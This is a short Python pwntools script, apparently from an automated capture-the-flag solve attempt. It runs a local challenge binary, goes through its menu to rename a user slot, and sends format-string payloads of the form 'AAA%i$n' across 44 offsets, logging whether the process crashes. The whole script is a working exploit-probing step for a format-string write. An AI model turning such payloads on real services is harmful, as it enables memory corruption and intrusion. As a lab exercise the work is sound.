#!/usr/bin/env python3
from pwn import *
import time

context.log_level = "error"
LD = "/work/solve/attempt-codex-01/libc/ld-linux-x86-64.so.2"
LIBDIR = "/work/solve/attempt-codex-01/libc"
BIN = "/work/solve/attempt-codex-01/extracted/chal/share/chal"

def run_payload(payload):
    io = process([LD, "--library-path", LIBDIR, BIN])
    try:
        io.recvuntil(b"> ", timeout=1)
        io.sendline(b"1")
        io.recvuntil(b"username: ", timeout=1)
        io.send(b"A\n")
        io.recvuntil(b"> ", timeout=1)
        io.sendline(b"4")
        io.recvuntil(b"slot: ", timeout=1)
        io.sendline(b"0")
        io.recvuntil(b"new username: ", timeout=1)
        io.send(payload + b"\n")
        io.recvuntil(b"> ", timeout=1)
        io.sendline(b"2")
        io.recvuntil(b"slot: ", timeout=1)
        io.sendline(b"0")
        out = io.recv(timeout=0.5)
        time.sleep(0.2)
        rc = io.poll(block=False)
        alive = rc is None
        if alive:
            io.sendline(b"6")
        return alive, out
    except Exception as e:
        return False, repr(e).encode()
    finally:
        try:
            io.close()
        except Exception:
            pass

for i in range(1, 45):
    payload = f"AAA%{i}$n".encode()
    alive, out = run_payload(payload)
    print(i, "alive" if alive else "dead", repr(out[:80]))
